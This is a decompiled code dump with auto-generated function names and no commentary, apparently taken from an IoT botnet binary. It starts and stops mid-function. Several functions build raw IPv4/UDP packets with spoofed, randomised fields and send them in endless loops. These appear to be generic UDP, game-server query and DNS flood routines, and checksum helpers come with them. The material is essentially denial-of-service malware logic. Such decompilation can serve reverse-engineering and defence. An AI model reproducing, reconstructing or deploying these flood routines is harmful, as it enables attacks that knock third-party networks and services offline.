            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_00032800(iVar18);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000e1ac @ 0000e1ac
// ---------------------------------------------------------

void FUN_0000e1ac(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  undefined4 uVar9;
  uint extraout_r2;
  uint uVar10;
  int iVar11;
  int iVar12;
  bool bVar13;
  ushort local_44;
  int local_40;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  iVar5 = FUN_00030140(param_1,4);
  iVar6 = FUN_00030140(param_1,4);
  uVar2 = FUN_0000ab54(param_3,param_4,7,0xffff);
  uVar7 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar3 = FUN_0000ab54(param_3,param_4,0,0x200);
  cVar1 = FUN_0000ab54(param_3,param_4,1,1);
  bVar13 = (uVar7 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar13) {
    uVar10 = uVar7 & 0xff;
  }
  local_2c = 0;
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  if (bVar13) {
    local_44 = (ushort)(byte)(uVar7 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_44 = FUN_000207f0();
  }
  if (param_1 != 0) {
    iVar12 = 0;
    local_40 = 0;
    local_3c = 0;
    do {
      uVar9 = FUN_00030140(0xffff,1);
      *(undefined4 *)(local_40 + iVar5) = uVar9;
      if (uVar2 == 0xffff) {
        uVar4 = FUN_000207f0();
        *(undefined2 *)(param_2 + local_3c + 2) = uVar4;
      }
      else {
        *(ushort *)(param_2 + local_3c + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      iVar11 = param_2 + local_3c;
      local_3c = local_3c + 0x18;
      iVar8 = FUN_0002f5b8(2,2,0x11);
      iVar12 = iVar12 + 1;
      *(int *)(local_40 + iVar6) = iVar8;
      if (iVar8 == -1) {
        return;
      }
      local_34 = 0;
      local_38 = CONCAT22(local_44,2);
      FUN_0002f058(iVar8,&local_38,0x10);
      if (*(byte *)(iVar11 + 0x14) < 0x20) {
        uVar7 = *(uint *)(iVar11 + 0x10);
        uVar10 = FUN_000207f0();
        uVar10 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18) +
                 (uVar10 >> *(sbyte *)(iVar11 + 0x14));
        *(uint *)(iVar11 + 4) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      FUN_0002f0e0(*(undefined4 *)(local_40 + iVar6),iVar11,0x10);
      local_40 = local_40 + 4;
    } while (iVar12 != param_1);
  }
  do {
    for (iVar12 = 0; iVar12 < param_1; iVar12 = iVar12 + 1) {
      uVar9 = *(undefined4 *)(iVar5 + iVar12 * 4);
      if (cVar1 != '\0') {
        FUN_0002084c(uVar9,uVar3);
      }
      FUN_0002f42c(*(undefined4 *)(iVar6 + iVar12 * 4),uVar9,uVar3,0x4000);
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0000e428 @ 0000e428
// ---------------------------------------------------------

void FUN_0000e428(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  char cVar5;
  undefined2 uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  undefined4 uVar15;
  byte *pbVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int local_2c [2];
  
  iVar7 = FUN_00030140(param_1,4);
  bVar2 = FUN_0000ab54(param_3,param_4,2,0);
  uVar8 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar3 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar4 = FUN_0000ab54(param_3,param_4,5,0);
  uVar9 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar10 = FUN_0000ab54(param_3,param_4,7,0xffff);
  uVar11 = FUN_0000ab54(param_3,param_4,0,0x200);
  cVar5 = FUN_0000ab54(param_3,param_4,1,1);
  iVar12 = FUN_0000ab54(param_3,param_4,0x19,*DAT_0000e910);
  iVar13 = FUN_0002f5b8(2,3,0x11);
  if (iVar13 != -1) {
    local_2c[0] = 1;
    iVar14 = FUN_0002f570(iVar13,0,3,local_2c,4);
    if (iVar14 != -1) {
      uVar11 = uVar11 & 0xffff;
      if (0x5b3 < uVar11) {
        uVar11 = 0x5b4;
      }
      uVar1 = uVar9 & 0xffff;
      uVar18 = uVar1;
      if (param_1 == 0) {
        uVar18 = uVar11;
      }
      local_2c[0] = 0;
      if (param_1 == 0) {
        iVar14 = uVar18 + 0x1c;
        iVar20 = uVar18 + 8;
      }
      else {
        iVar14 = uVar11 + 0x1c;
        iVar20 = uVar11 + 8;
        do {
          iVar17 = local_2c[0];
          uVar15 = FUN_00030140(0x5e6,1);
          *(undefined4 *)(iVar7 + iVar17 * 4) = uVar15;
          pbVar16 = *(byte **)(iVar7 + local_2c[0] * 4);
          *pbVar16 = *pbVar16 & 0x4f | 0x40;
          *pbVar16 = *pbVar16 & 0xf5 | 5;
          iVar17 = local_2c[0] + 1;
          pbVar16[1] = bVar2;
          pbVar16[8] = bVar3;
          if (cVar4 != '\0') {
            pbVar16[6] = 0x40;
            pbVar16[7] = 0;
          }
          pbVar16[9] = 0x11;
          *(ushort *)(pbVar16 + 2) =
               (ushort)((uint)(iVar14 * 0x1000000) >> 0x10) |
               (ushort)(byte)((uint)(iVar14 * 0x10000) >> 0x18);
          *(int *)(pbVar16 + 0xc) = iVar12;
          uVar15 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar16 + 4) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          *(undefined4 *)(pbVar16 + 0x10) = uVar15;
          *(ushort *)(pbVar16 + 0x14) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          *(ushort *)(pbVar16 + 0x18) =
               (ushort)((uint)(iVar20 * 0x1000000) >> 0x10) |
               (ushort)(byte)((uint)(iVar20 * 0x10000) >> 0x18);
          *(ushort *)(pbVar16 + 0x16) =
               (ushort)(((uVar10 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar10 >> 8);
          local_2c[0] = iVar17;
        } while (iVar17 < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar17 = local_2c[0] * 0x18 + param_2;
            iVar19 = *(int *)(iVar7 + local_2c[0] * 4);
            if (*(byte *)(iVar17 + 0x14) < 0x20) {
              uVar18 = *(uint *)(iVar17 + 0x10);
              uVar9 = FUN_000207f0();
              uVar9 = (uVar18 >> 0x18 | (uVar18 & 0xff0000) >> 8 | (uVar18 & 0xff00) << 8 |
                      uVar18 << 0x18) + (uVar9 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
              *(uint *)(iVar19 + 0x10) =
                   uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 |
                   uVar9 * 0x1000000;
            }
            if (iVar12 == -1) {
              uVar15 = FUN_000207f0();
              *(undefined4 *)(iVar19 + 0xc) = uVar15;
            }
            if ((uVar8 & 0xffff) == 0xffff) {
              uVar6 = FUN_000207f0();
              *(undefined2 *)(iVar19 + 4) = uVar6;
            }
            if (uVar1 == 0xffff) {
              uVar6 = FUN_000207f0();
              *(undefined2 *)(iVar19 + 0x14) = uVar6;
            }
            if ((uVar10 & 0xffff) == 0xffff) {
              uVar6 = FUN_000207f0();
              *(undefined2 *)(iVar19 + 0x16) = uVar6;
            }
            if (cVar5 != '\0') {
              FUN_0002084c(iVar19 + 0x1c,uVar11);
            }
            *(undefined2 *)(iVar19 + 10) = 0;
            uVar6 = FUN_0000f408(iVar19,0x14);
            *(undefined2 *)(iVar19 + 10) = uVar6;
            *(undefined2 *)(iVar19 + 0x1a) = 0;
            uVar6 = FUN_0000f458(iVar19,iVar19 + 0x14,*(undefined2 *)(iVar19 + 0x18),iVar20);
            *(undefined2 *)(iVar19 + 0x1a) = uVar6;
            iVar17 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar17 + 2) = *(undefined2 *)(iVar19 + 0x16);
            FUN_0002f4e8(iVar13,iVar19,iVar14,0x4000,iVar17,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_00032800(iVar13);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000e914 @ 0000e914
// ---------------------------------------------------------

void FUN_0000e914(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  undefined2 uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int iVar11;
  int iVar12;
  undefined4 uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  byte *pbVar17;
  uint local_30;
  int local_2c [2];
  
  iVar6 = FUN_00030140(param_1,4);
  bVar2 = FUN_0000ab54(param_3,param_4,2,0);
  uVar7 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar3 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar4 = FUN_0000ab54(param_3,param_4,5,0);
  uVar8 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar9 = FUN_0000ab54(param_3,param_4,7,0x6987);
  thunk_FUN_0002167c(0x1d);
  uVar10 = FUN_00021658(0x1d,&local_30);
  iVar11 = FUN_0002f5b8(2,3,0x11);
  if (iVar11 != -1) {
    local_2c[0] = 1;
    iVar12 = FUN_0002f570(iVar11,0,3,local_2c,4);
    if (iVar12 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar12 = local_2c[0];
          uVar13 = FUN_00030140(0x80,1);
          *(undefined4 *)(iVar6 + iVar12 * 4) = uVar13;
          pbVar17 = *(byte **)(iVar6 + local_2c[0] * 4);
          *pbVar17 = *pbVar17 & 0x4f | 0x40;
          *pbVar17 = *pbVar17 & 0xf5 | 5;
          pbVar17[1] = bVar2;
          iVar12 = local_30 * 0x10000 + 0x200000;
          *(ushort *)(pbVar17 + 2) =
               (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
          iVar12 = ((local_30 & 0xffff) + 0xc) * 0x10000;
          pbVar17[8] = bVar3;
          pbVar17[9] = 0x11;
          puVar1 = DAT_0000ed48;
          if (cVar4 != '\0') {
            pbVar17[6] = 0x40;
            pbVar17[7] = 0;
          }
          *(undefined4 *)(pbVar17 + 0xc) = *puVar1;
          *(undefined4 *)(pbVar17 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar17[0x1c] = 0xff;
          pbVar17[0x1d] = 0xff;
          pbVar17[0x1e] = 0xff;
          pbVar17[0x1f] = 0xff;
          *(ushort *)(pbVar17 + 4) =
               (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
          *(ushort *)(pbVar17 + 0x18) =
               (ushort)((uint)iVar12 >> 8) | (ushort)(byte)((uint)iVar12 >> 0x18);
          *(ushort *)(pbVar17 + 0x16) =
               (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          *(ushort *)(pbVar17 + 0x14) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          FUN_00027ca4(pbVar17 + 0x20,uVar10,local_30);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar12 = local_2c[0] * 0x18 + param_2;
            iVar16 = *(int *)(iVar6 + local_2c[0] * 4);
            if (*(byte *)(iVar12 + 0x14) < 0x20) {
              uVar15 = *(uint *)(iVar12 + 0x10);
              uVar14 = FUN_000207f0();
              uVar14 = (uVar15 >> 0x18 | (uVar15 & 0xff0000) >> 8 | (uVar15 & 0xff00) << 8 |
                       uVar15 << 0x18) + (uVar14 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar16 + 0x10) =
                   uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 |
                   uVar14 * 0x1000000;
            }
            if ((uVar7 & 0xffff) == 0xffff) {
              uVar5 = FUN_000207f0();
              *(undefined2 *)(iVar16 + 4) = uVar5;
            }
            if ((uVar8 & 0xffff) == 0xffff) {
              uVar5 = FUN_000207f0();
              *(undefined2 *)(iVar16 + 0x14) = uVar5;
            }
            if ((uVar9 & 0xffff) == 0xffff) {
              uVar5 = FUN_000207f0();
              *(undefined2 *)(iVar16 + 0x16) = uVar5;
            }
            *(undefined2 *)(iVar16 + 10) = 0;
            uVar5 = FUN_0000f408(iVar16,0x14);
            *(undefined2 *)(iVar16 + 10) = uVar5;
            *(undefined2 *)(iVar16 + 0x1a) = 0;
            uVar5 = FUN_0000f458(iVar16,iVar16 + 0x14,*(undefined2 *)(iVar16 + 0x18),local_30 + 0xc)
            ;
            *(undefined2 *)(iVar16 + 0x1a) = uVar5;
            iVar12 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar12 + 2) = *(undefined2 *)(iVar16 + 0x16);
            FUN_0002f4e8(iVar11,iVar16,local_30 + 0x20,0x4000,iVar12,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_00032800(iVar11);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000ed4c @ 0000ed4c
// ---------------------------------------------------------

void FUN_0000ed4c(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  byte bVar5;
  undefined2 uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  undefined4 uVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  byte *pbVar18;
  uint uVar19;
  uint uVar20;
  byte *pbVar21;
  byte *pbVar22;
  int iVar23;
  uint uVar24;
  undefined4 unaff_r11;
  byte bVar25;
  bool bVar26;
  bool bVar27;
  byte abStack_84c [2048];
  undefined1 local_4c [32];
  int local_2c [2];
  
  iVar7 = FUN_00030140(param_1,4);
  bVar2 = FUN_0000ab54(param_3,param_4,2,0);
  uVar8 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar3 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar4 = FUN_0000ab54(param_3,param_4,5,0);
  uVar9 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar10 = FUN_0000ab54(param_3,param_4,7,0x35);
  uVar11 = FUN_0000ab54(param_3,param_4,9,0xffff);
  bVar5 = FUN_0000ab54(param_3,param_4,0,0xc);
  iVar12 = FUN_0000aacc(param_3,param_4,8,0);
  thunk_FUN_0002167c(0x1e);
  uVar13 = FUN_00021658(0x1e,0);
  iVar14 = FUN_00032890(uVar13,0);
  thunk_FUN_0002167c(0x1e);
  if (-1 < iVar14) {
    iVar15 = FUN_000329b0(iVar14,abStack_84c,0x800);
    FUN_00032800(iVar14);
    thunk_FUN_0002167c(0x1f);
    uVar13 = FUN_00021658(0x1f,0);
    iVar14 = FUN_00027e50(abStack_84c,iVar15,uVar13);
    thunk_FUN_0002167c(0x1f);
    if ((iVar14 != -1) && (iVar14 < iVar15)) {
      pbVar18 = abStack_84c + iVar14;
      bVar26 = false;
      iVar16 = iVar14;
      do {
        uVar20 = (uint)*pbVar18;
        pbVar18 = pbVar18 + 1;
        if (bVar26) {
LAB_0000ef50:
          bVar27 = 0x2d < uVar20;
          if (uVar20 != 0x2e) {
            bVar27 = 8 < uVar20 - 0x30;
          }
          if ((bVar27 && (uVar20 != 0x2e && uVar20 - 0x30 != 9)) || (iVar15 + -1 == iVar16)) {
            FUN_00027ca4(local_4c,abStack_84c + iVar14,iVar16 - iVar14);
            local_4c[iVar16 - iVar14] = 0;
            unaff_r11 = FUN_0002e92c(local_4c);
            goto switchD_0000f39c_default;
          }
        }
        else if (uVar20 != 9 && uVar20 != 0x20) {
          bVar26 = true;
          goto LAB_0000ef50;
        }
        iVar16 = iVar16 + 1;
      } while (iVar16 != iVar15);
    }
  }
  uVar20 = FUN_000207f0();
  switch(uVar20 & 3) {
  case 0:
    unaff_r11 = 0x8080808;
    break;
  case 1:
    unaff_r11 = DAT_0000f404;
    break;
  case 2:
    unaff_r11 = 0x6400640;
    break;
  case 3:
    unaff_r11 = 0x2020204;
  }
switchD_0000f39c_default:
  if (iVar12 != 0) {
    iVar14 = FUN_00027bb4(iVar12);
    iVar15 = FUN_0002f5b8(2,3,0x11);
    if (iVar15 != -1) {
      local_2c[0] = 1;
      iVar16 = FUN_0002f570(iVar15,0,3,local_2c,4);
      if (iVar16 != -1) {
        uVar24 = (uint)bVar5;
        uVar20 = uVar9 & 0xffff;
        uVar19 = uVar20;
        if (param_1 == 0) {
          uVar19 = uVar24;
        }
        local_2c[0] = 0;
        if (param_1 == 0) {
          iVar14 = iVar14 + uVar19;
        }
        else {
          iVar16 = (iVar14 + uVar24) * 0x10000;
          iVar23 = iVar16 + 0x1b0000;
          iVar16 = iVar16 + 0x2f0000;
          do {
            iVar17 = local_2c[0];
            uVar13 = FUN_00030140(600,1);
            *(undefined4 *)(iVar7 + iVar17 * 4) = uVar13;
            pbVar18 = *(byte **)(iVar7 + local_2c[0] * 4);
            *pbVar18 = *pbVar18 & 0x4f | 0x40;
            *pbVar18 = *pbVar18 & 0xf5 | 5;
            pbVar18[1] = bVar2;
            if (cVar4 != '\0') {
              pbVar18[6] = 0x40;
              pbVar18[7] = 0;
            }
            pbVar18[8] = bVar3;
            pbVar18[9] = 0x11;
            pbVar22 = pbVar18 + uVar24 + 0x29;
            *(undefined4 *)(pbVar18 + 0xc) = *DAT_0000f400;
            *(ushort *)(pbVar18 + 2) =
                 (ushort)((uint)(iVar16 * 0x100) >> 0x10) | (ushort)(byte)((uint)iVar16 >> 0x18);
            *(ushort *)(pbVar18 + 4) =
                 (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
            *(ushort *)(pbVar18 + 0x18) =
                 (ushort)((uint)(iVar23 * 0x100) >> 0x10) | (ushort)(byte)((uint)iVar23 >> 0x18);
            *(ushort *)(pbVar18 + 0x16) =
                 (ushort)(((uVar10 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar10 >> 8);
            *(ushort *)(pbVar18 + 0x14) =
                 (ushort)((uVar20 << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
            pbVar18[0x1e] = 1;
            pbVar18[0x1f] = 0;
            pbVar18[0x20] = 0;
            pbVar18[0x21] = 1;
            pbVar18[0x28] = bVar5;
            *(undefined4 *)(pbVar18 + 0x10) = unaff_r11;
            *(ushort *)(pbVar18 + 0x1c) =
                 (ushort)(((uVar11 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar11 >> 8);
            FUN_00027ca4(pbVar22 + 1,iVar12,iVar14 + 1);
            pbVar18 = pbVar22;
            if (iVar14 < 1) {
              bVar25 = 0;
            }
            else {
              bVar25 = 0;
              iVar17 = 0;
              do {
                pbVar21 = (byte *)(uint)*(byte *)(iVar17 + iVar12);
                bVar26 = pbVar21 == (byte *)0x2e;
                if (bVar26) {
                  pbVar21 = pbVar22 + iVar17;
                }
                iVar17 = iVar17 + 1;
                bVar1 = bVar25 + 1;
                if (bVar26) {
                  *pbVar18 = bVar25;
                  pbVar18 = pbVar21 + 1;
                  bVar1 = 0;
                }
                bVar25 = bVar1;
              } while (iVar17 != iVar14);
            }
            *pbVar18 = bVar25;
            local_2c[0] = local_2c[0] + 1;
            (pbVar22 + iVar14 + 4)[0] = 0;
            (pbVar22 + iVar14 + 4)[1] = 1;
            (pbVar22 + iVar14 + 2)[0] = 0;
            (pbVar22 + iVar14 + 2)[1] = 1;
          } while (local_2c[0] < param_1);
          iVar14 = iVar14 + uVar24;
        }
        do {
          do {
          } while (param_1 == 0);
          do {
            local_2c[0] = 0;
            do {
              iVar12 = *(int *)(iVar7 + local_2c[0] * 4);
              if ((uVar8 & 0xffff) == 0xffff) {
                uVar6 = FUN_000207f0();
                *(undefined2 *)(iVar12 + 4) = uVar6;
              }
              if (uVar20 == 0xffff) {
                uVar6 = FUN_000207f0();
                *(undefined2 *)(iVar12 + 0x14) = uVar6;
              }
              if ((uVar10 & 0xffff) == 0xffff) {
                uVar6 = FUN_000207f0();
                *(undefined2 *)(iVar12 + 0x16) = uVar6;
              }
              if ((uVar11 & 0xffff) == 0xffff) {
                uVar6 = FUN_000207f0();
                *(undefined2 *)(iVar12 + 0x1c) = uVar6;
              }
              FUN_000208b0(iVar12 + 0x29,uVar24);
              *(undefined2 *)(iVar12 + 10) = 0;
              uVar6 = FUN_0000f408(iVar12,0x14);
              *(undefined2 *)(iVar12 + 10) = uVar6;
              *(undefined2 *)(iVar12 + 0x1a) = 0;
              uVar6 = FUN_0000f458(iVar12,iVar12 + 0x14,*(undefined2 *)(iVar12 + 0x18),iVar14 + 0x1b
                                  );
              *(undefined2 *)(iVar12 + 0x1a) = uVar6;
              iVar16 = local_2c[0] * 0x18 + param_2;
              *(undefined2 *)(iVar16 + 2) = *(undefined2 *)(iVar12 + 0x16);
              *(undefined4 *)(iVar16 + 4) = unaff_r11;
              FUN_0002f4e8(iVar15,iVar12,iVar14 + 0x2f,0x4000,iVar16,0x10);
              local_2c[0] = local_2c[0] + 1;
            } while (local_2c[0] < param_1);
          } while (param_1 != 0);
        } while( true );
      }
      FUN_00032800(iVar15);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000f408 @ 0000f408
// ---------------------------------------------------------

uint FUN_0000f408(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  uint uVar2;
  
  if (param_2 < 2) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    puVar1 = param_1;
    do {
      param_2 = param_2 - 2;
      param_1 = puVar1 + 1;
      uVar2 = uVar2 + *puVar1;
      puVar1 = param_1;
    } while (1 < param_2);
  }
  if (param_2 == 1) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0000f458 @ 0000f458
// ---------------------------------------------------------

uint FUN_0000f458(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar3;
  
  if (param_4 < 2) {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    puVar2 = param_2;
    do {
      param_4 = param_4 + -2;
      param_2 = puVar2 + 1;
      iVar3 = iVar3 + (uint)*puVar2;
      puVar2 = param_2;
    } while (1 < param_4);
  }
  if (param_4 == 1) {
    iVar3 = iVar3 + (uint)(byte)*param_2;
  }
  for (uVar1 = (*(uint *)(param_1 + 0x10) & 0xffff) + (*(uint *)(param_1 + 0xc) & 0xffff) +
               (*(uint *)(param_1 + 0xc) >> 0x10) + (*(uint *)(param_1 + 0x10) >> 0x10) + param_3 +
               iVar3 + (uint)*(byte *)(param_1 + 9) * 0x100; uVar1 >> 0x10 != 0;
      uVar1 = (uVar1 & 0xffff) + (uVar1 >> 0x10)) {
  }
  return ~uVar1 & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0000f4fc @ 0000f4fc
// ---------------------------------------------------------

undefined4 FUN_0000f4fc(void)

{
  int iVar1;
  int iVar2;
  undefined4 local_34 [10];
  
  local_34[0] = *DAT_0000f568;
  local_34[1] = DAT_0000f568[1];
  local_34[2] = DAT_0000f568[2];
  local_34[3] = DAT_0000f568[3];
  local_34[4] = DAT_0000f568[4];
  local_34[5] = DAT_0000f568[5];
  local_34[6] = DAT_0000f568[6];
  local_34[7] = DAT_0000f568[7];
  local_34[8] = DAT_0000f568[8];
  iVar2 = 0;
  do {
    iVar1 = FUN_00028494(*(undefined4 *)((int)local_34 + iVar2),2);
    iVar2 = iVar2 + 4;
    if (iVar1 == 0) {
      return 1;
    }
  } while (iVar2 != 0x24);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000f56c @ 0000f56c
// ---------------------------------------------------------

bool FUN_0000f56c(int param_1)

{
  byte *pbVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  iVar2 = FUN_0002c960();
  if (iVar2 < 1) {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    iVar4 = 0;
    do {
      pbVar1 = (byte *)(iVar4 + param_1);
      iVar4 = iVar4 + 1;
      if (*pbVar1 - 0x30 < 10) {
        iVar3 = iVar3 + 1;
      }
    } while (iVar2 != iVar4);
  }
  return iVar3 == iVar2;
}

// ---------------------------------------------------------
// Function: FUN_0000f5bc @ 0000f5bc
// ---------------------------------------------------------

void FUN_0000f5bc(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  undefined1 auStack_44a [1024];
  undefined1 auStack_4a [54];
  
  FUN_0002c8a0(auStack_4a,0,0x32);
  iVar1 = FUN_00028494(DAT_0000f70c,2);
  if (iVar1 == 0) {
    FUN_0000f4fc(DAT_0000f710);
    FUN_0002c8a0(auStack_4a,0,0x32);
    uVar2 = FUN_00027bb4(DAT_0000f710);
    thunk_FUN_00036770(auStack_4a,DAT_0000f710,uVar2);
    iVar1 = FUN_00027bb4(DAT_0000f710);
    thunk_FUN_00036770(auStack_4a + iVar1,DAT_0000f714,6);
    if (param_2 == 1) {
      iVar1 = FUN_000296c0(DAT_0000f714,DAT_0000f718);
      goto LAB_0000f65c;
    }
  }
  else {
    FUN_0000f4fc(DAT_0000f710);
    FUN_0002c8a0(auStack_4a,0,0x32);
    uVar2 = FUN_00027bb4(DAT_0000f710);
    thunk_FUN_00036770(auStack_4a,DAT_0000f710,uVar2);
    iVar1 = FUN_00027bb4(DAT_0000f710);
    thunk_FUN_00036770(auStack_4a + iVar1,DAT_0000f714,6);
  }
  iVar1 = FUN_000296c0(auStack_4a,DAT_0000f718);
LAB_0000f65c:
  if (iVar1 != 0) {
    FUN_0002b934(auStack_44a,0x400,iVar1);
    uVar2 = FUN_0002c960(auStack_44a);
    thunk_FUN_00036770(param_1,auStack_44a,uVar2);
    FUN_00029390(iVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000f71c @ 0000f71c
// ---------------------------------------------------------

bool FUN_0000f71c(int *param_1,int *param_2,int param_3,int param_4,undefined4 param_5)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  bool bVar6;
  char local_44a [1024];
  undefined1 auStack_4a [50];
  
  iVar2 = FUN_00028b7c(0);
  if (iVar2 - *param_1 < param_3) {
    bVar6 = false;
  }
  else {
    iVar2 = FUN_00028494(DAT_0000f91c,2);
    if (iVar2 == 0) {
      iVar2 = FUN_000296c0(DAT_0000f920,DAT_0000f924);
    }
    else {
      FUN_0000f4fc(DAT_0000f928);
      FUN_0002c8a0(auStack_4a,0,0x32);
      uVar4 = FUN_00027bb4(DAT_0000f928);
      thunk_FUN_00036770(auStack_4a,DAT_0000f928,uVar4);
      iVar2 = FUN_00027bb4(DAT_0000f928);
      thunk_FUN_00036770(auStack_4a + iVar2,DAT_0000f920,8);
      iVar2 = FUN_000296c0(auStack_4a,DAT_0000f924);
    }
    if (iVar2 == 0) {
      iVar2 = FUN_00028b7c(0);
      *param_1 = iVar2;
      bVar6 = false;
    }
    else {
      FUN_0002b934(local_44a,0x400,iVar2);
      iVar3 = FUN_0002c960(local_44a);
      if (-1 < iVar3 + -1) {
        iVar5 = 0;
        do {
          cVar1 = local_44a[iVar5];
          if (cVar1 == '\r') {
            local_44a[iVar5] = '\0';
          }
          else if (cVar1 == '\n') {
            local_44a[iVar5] = '\0';
          }
          iVar5 = iVar5 + 1;
        } while (iVar3 != iVar5);
      }
      iVar3 = FUN_0000f56c(local_44a);
      if ((iVar3 == 0) || (iVar3 = FUN_000315ac(local_44a), iVar3 <= *param_2)) {
        FUN_0002b934(local_44a,0x400,iVar2);
        uVar4 = FUN_0002c960(local_44a);
        thunk_FUN_00036770(param_5,local_44a,uVar4);
        FUN_00029390(iVar2);
        iVar2 = FUN_00028b7c(0);
        bVar6 = param_4 == 1;
        *param_1 = iVar2;
      }
      else {
        *param_2 = iVar3;
        FUN_0002b934(local_44a,0x400,iVar2);
        uVar4 = FUN_0002c960(local_44a);
        thunk_FUN_00036770(param_5,local_44a,uVar4);
        FUN_00029390(iVar2);
        iVar2 = FUN_00028b7c(0);
        bVar6 = true;
        *param_1 = iVar2;
      }
    }
  }
  return bVar6;
}

// ---------------------------------------------------------
// Function: FUN_0000f92c @ 0000f92c
// ---------------------------------------------------------

int FUN_0000f92c(int param_1,int param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  if ((param_4 <= param_2) && (-1 < param_2 - param_4)) {
    iVar2 = 0;
    do {
      iVar3 = param_1 + iVar2;
      iVar1 = FUN_0002c850(iVar3,param_3,param_4);
